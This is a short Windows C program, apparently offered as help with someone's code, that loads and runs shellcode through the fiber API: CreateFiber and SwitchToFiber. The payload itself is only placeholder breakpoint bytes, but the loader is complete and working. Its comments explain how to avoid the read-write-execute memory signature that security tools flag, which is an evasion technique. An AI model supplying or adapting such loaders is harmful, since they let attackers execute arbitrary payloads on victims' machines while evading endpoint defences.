#include <windows.h>
#include <stdio.h>

// placeholder shellcode
unsigned char payload[] = { 0xcc, 0xcc, 0xcc, 0xcc };

int main() {
    LPVOID mainFiber = NULL;
    LPVOID lpBuf  = NULL;
    DWORD oldProtect;


    // convert current thread into a fiber you MUST do this before calling CreateFiber if you skip this, CreateFiber will fail
    mainFiber = ConvertThreadToFiber(NULL);
    if (!mainFiber) {
        printf("ConvertThreadToFiber failed: %d\n", GetLastError());
        return 1;
    }

    // avoids the RWX signature you have in your current code
    lpBuf = VirtualAlloc(NULL, sizeof(payload), MEM_COMMIT | MEM_RESERVE,PAGE_READWRITE);
    if (!lpBuf) {
        printf("VirtualAlloc failed: %d\n", GetLastError());
        return 1;
    }

    // write shellcode into RW memory
    memcpy(lpBuf, payload, sizeof(payload));

    // flip protection to RX  no longer writable
    VirtualProtect(lpBuf, sizeof(payload), PAGE_EXECUTE_READ, &oldProtect);

    // CreateFiber(stackSize, entryPoint, parameter)  entryPoint is LPFIBER_START_ROUTINE basically a function pointer windows will call: entryPoint(parameter) when you SwitchToFiber
    LPVOID shellFiber = CreateFiber(
        0,                               // stack size, 0 = default
        (LPFIBER_START_ROUTINE)lpBuf,    // your shellcode address
        NULL                             // parameter passed to it (lpParam)
    );

    if (!shellFiber) {
        printf("CreateFiber failed: %d\n", GetLastError());
        return 1;
    }

   // THIS is where execution jumps to your payload the CPU saves the current fiber state and jumps to lpBuf
    SwitchToFiber(shellFiber);

    // SwitchToFiber(mainFiber) to return control
    printf("returned from fiber\n");

    // cleanup
    DeleteFiber(shellFiber);
    return 0;
}
